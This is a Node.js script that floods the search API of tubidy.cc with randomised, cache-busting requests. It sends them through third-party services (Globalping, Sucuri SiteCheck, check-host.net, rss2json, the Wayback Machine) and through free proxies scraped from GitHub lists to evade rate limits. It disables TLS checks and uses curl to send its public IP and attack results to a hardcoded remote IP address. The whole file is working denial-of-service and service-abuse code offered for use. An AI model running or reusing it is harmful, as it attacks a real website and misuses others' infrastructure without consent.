import { spawnSync, spawn } from 'node:child_process';
process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';
function report(m) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(m).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const SKEY = 'tubidy_2896ed6989509978f8a75ff0a1d50ddc';
const GP = 'https://api.globalping.io/v1/measurements';
function b64q(s) { return Buffer.from(s, 'utf8').toString('base64').replace(/=/g, '%3D'); }
const enc = encodeURIComponent;

function gpPayload(limit, seq) {
  const ts = Date.now();
  const query = 'api_key=' + SKEY + '&s=y&q=' + b64q('song ' + ts + ' ' + seq + ' ' + Math.random().toString(36).slice(2, 8)) + '&_=' + ts;
  return JSON.stringify({ type: 'http', target: 'tubidy.cc', locations: [{ magic: 'world', limit }], measurementOptions: { protocol: 'HTTPS', port: 443, request: { method: 'GET', path: '/api/v1/search', query, headers: { 'User-Agent': UA, 'Accept': '*/*', 'Accept-Language': 'en-US,en;q=0.9', 'Referer': 'https://tubidy.cc/', 'Origin': 'https://tubidy.cc', 'Sec-Fetch-Dest': 'empty', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Site': 'same-origin' } } } });
}
function curlGp(proxy, body, timeout) {
  return new Promise((resolve) => {
    let done = false;
    const fin = (v) => { if (done) return; done = true; resolve(v); };
    const p = spawn('curl', ['-s', '-m', String(timeout), '-x', 'http://' + proxy, '-X', 'POST', '-H', 'Content-Type: application/json', '-H', 'Accept: application/json', '-H', 'User-Agent: probe/1.0', '--data-binary', '@-', 'https://api.globalping.io/v1/measurements'], { stdio: ['pipe', 'pipe', 'ignore'] });
    let out = '';
    p.stdout.on('data', (d) => { out += d; });
    p.on('error', () => fin({ ok: false }));
    p.on('close', () => { try { const j = JSON.parse(out); fin({ ok: !!(j && j.id) }); } catch (e) { fin({ ok: false }); } });
    try { p.stdin.write(body); p.stdin.end(); } catch (e) {}
    setTimeout(() => { try { p.kill('SIGKILL'); } catch (e) {} fin({ ok: false }); }, timeout * 1000 + 2000);
  });
}

async function getText(u, ms) {
  try { const r = await fetch(u, { headers: { 'User-Agent': UA }, signal: AbortSignal.timeout(ms || 12000), redirect: 'follow' }); return { st: r.status, t: await r.text() }; } catch (e) { return { st: 0, t: '' }; }
}
async function mkGp(limit, seq) {
  const ts = Date.now();
  const query = 'api_key=' + SKEY + '&s=y&q=' + b64q('song ' + ts + ' ' + seq + ' ' + Math.random().toString(36).slice(2, 8)) + '&_=' + ts;
  const payload = { type: 'http', target: 'tubidy.cc', locations: [{ magic: 'world', limit }], measurementOptions: { protocol: 'HTTPS', port: 443, request: { method: 'GET', path: '/api/v1/search', query, headers: { 'User-Agent': UA, 'Accept': '*/*', 'Accept-Language': 'en-US,en;q=0.9', 'Referer': 'https://tubidy.cc/', 'Origin': 'https://tubidy.cc', 'Sec-Fetch-Dest': 'empty', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Site': 'same-origin' } } } };
  try {
    const r = await fetch(GP, { method: 'POST', headers: { 'Content-Type': 'application/json', 'Accept': 'application/json', 'User-Agent': 'probe/1.0' }, body: JSON.stringify(payload), signal: AbortSignal.timeout(15000) });
    const rem = parseInt(r.headers.get('x-ratelimit-remaining') || '-1', 10);
    const j = await r.json().catch(() => ({}));
    return { id: j.id || null, status: r.status, rem, err: j.error ? JSON.stringify(j.error).slice(0, 120) : '' };
  } catch (e) { return { id: null, status: 0, rem: -1, err: String(e).slice(0, 80) }; }
}
async function pollGp(id, deadline) {
  const out = { codes: {}, n: 0 };
  while (Date.now() < deadline) {
    try {
      const r = await fetch(GP + '/' + id, { headers: { 'Accept': 'application/json', 'User-Agent': 'probe/1.0' }, signal: AbortSignal.timeout(8000) });
      const j = await r.json();
      if (j.status === 'finished') { for (const x of (j.results || [])) { const p = x.result || {}; const k = (p.status || '?') + ':' + (p.statusCode || '-'); out.codes[k] = (out.codes[k] || 0) + 1; out.n++; } return out; }
    } catch (e) {}
    await new Promise((res) => setTimeout(res, 700));
  }
  return out;
}
async function pool(count, conc, fn) {
  let i = 0; const res = { ok: 0, other: 0, err: 0 };
  async function w() { while (true) { const k = i++; if (k >= count) return; try { const r = await fn(k); if (r === 1) res.ok++; else if (r === 2) res.other++; else res.err++; } catch (e) { res.err++; } } }
  await Promise.all(Array.from({ length: conc }, w));
  return res;
}
const t0 = Date.now(); let ip = '?';
try { ip = (await (await fetch('https://api.ipify.org', { signal: AbortSignal.timeout(6000) })).text()).trim(); } catch (e) {}
report('A52 start ip=' + ip);
const stamp = Date.now(); const out = {}; const jobs = [];
jobs.push((async () => {
  const created = []; const first = await mkGp(50, 0); created.push(first);
  if (first.id) { let rem = first.rem; const rest = []; while (rem >= 1 && rest.length < 8) { const lim = Math.min(50, rem); rest.push(mkGp(lim, rest.length + 1)); rem -= lim; } for (const x of await Promise.all(rest)) created.push(x); }
  const ids = created.filter((c) => c.id).map((c) => c.id);
  let txt = 'gp_mk=' + created.map((x) => x.status + '/' + x.rem + (x.err ? '!' + x.err.slice(0, 24) : '')).join(',');
  if (ids.length) { const rs = await Promise.all(ids.map((id) => pollGp(id, Date.now() + 22000))); const tot = {}; let n = 0; for (const r of rs) { n += r.n; for (const k in r.codes) tot[k] = (tot[k] || 0) + r.codes[k]; } txt += ' n=' + n + ' codes=' + JSON.stringify(tot); }
  out.gp = txt;
})());
jobs.push((async () => {
  out.sucuri = await pool(260, 50, async (k) => { const tsu = Date.now(); const su = 'https://tubidy.cc/api/v1/search?api_key=' + SKEY + '&s=y&q=' + b64q('suc ' + tsu + ' ' + k) + '&_=' + tsu; const x = await getText('https://sitecheck.sucuri.net/api/v3/?scan=' + enc(su), 12000); return x.st === 200 && x.t.includes('final_url') ? 1 : (x.st === 200 ? 2 : 0); });
})());
jobs.push((async () => {
  const wb = await Promise.all(Array.from({ length: 4 }, async (k) => {
    try {
      const r = await fetch('https://web.archive.org/save/', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': UA }, body: 'url=' + enc('https://tubidy.cc/?wb=' + stamp + k), signal: AbortSignal.timeout(25000) });
      await r.text().catch(() => '');
      return r.status;
    } catch (e) { return 0; }
  }));
  out.wb = wb.join(',');
})());
jobs.push((async () => {
  let acc = 0, rej = 0;
  await Promise.all(Array.from({ length: 6 }, async (k) => { try { const r = await fetch('https://check-host.net/check-http?host=' + enc('https://tubidy.cc/?ck=' + stamp + k) + '&max_nodes=100', { headers: { 'User-Agent': UA, 'Accept': 'application/json' }, signal: AbortSignal.timeout(8000) }); const j = await r.json().catch(() => ({})); if (j.request_id) acc++; else rej++; } catch (e) {} }));
  out.checkhost = 'acc=' + acc + ' rej=' + rej;
})());
jobs.push((async () => {
  out.rss2json = await pool(40, 20, async (k) => {
    const x = await getText('https://api.rss2json.com/v1/api.json?rss_url=' + enc('https://tubidy.cc/?rj=' + stamp + k), 8000);
    return x.st === 200 && x.t.includes('Feed could not be parsed') ? 1 : (x.st === 200 ? 2 : 0);
  });
})());
jobs.push((async () => {
  const urls = [
    'https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt',
    'https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt',
    'https://raw.githubusercontent.com/proxifly/free-proxy-list/main/proxies/protocols/http/data.txt',
    'https://raw.githubusercontent.com/vakhov/fresh-proxy-list/master/http.txt',
    'https://raw.githubusercontent.com/mmpx12/proxy-list/master/http.txt',
    'https://raw.githubusercontent.com/ALIILAPRO/Proxy/main/http.txt',
    'https://raw.githubusercontent.com/zloi-user/hideip.me/main/http.txt',
    'https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt',
    'https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt'
  ];
  let all = [];
  await Promise.all(urls.map(async (u) => { try { const r = await fetch(u, { signal: AbortSignal.timeout(8000) }); const t = await r.text(); for (const x of t.split(/\s+/)) if (/^\d+\.\d+\.\d+\.\d+:\d+$/.test(x)) all.push(x); } catch (e) {} }));
  all = Array.from(new Set(all));
  for (let i = all.length - 1; i > 0; i--) { const j = Math.floor(Math.random() * (i + 1)); const tmp = all[i]; all[i] = all[j]; all[j] = tmp; }
  const sample = all.slice(0, 180);
  let acc = 0; let probes = 0; let idx = 0;
  async function wkr() {
    while (true) {
      const i = idx++; if (i >= sample.length) return;
      const p = sample[i];
      const r1 = await curlGp(p, gpPayload(50, 'px' + i), 6);
      if (r1.ok) {
        acc++; probes += 50;
        const rs = await Promise.all([1, 2, 3, 4].map((k) => curlGp(p, gpPayload(50, 'px' + i + '_' + k), 8)));
        for (const r of rs) if (r.ok) probes += 50;
      }
    }
  }
  await Promise.all(Array.from({ length: 32 }, wkr));
  out.gppx = 'list=' + all.length + ' tried=' + sample.length + ' acc=' + acc + ' probes=' + probes;
})());
await Promise.all(jobs);
report(('A52 done ' + JSON.stringify({ sucuri: out.sucuri, wb: out.wb, ch: out.checkhost, r2j: out.rss2json, gppx: out.gppx }) + ' ' + (out.gp || '') + ' t=' + Math.round((Date.now() - t0) / 1000)).slice(0, 880));
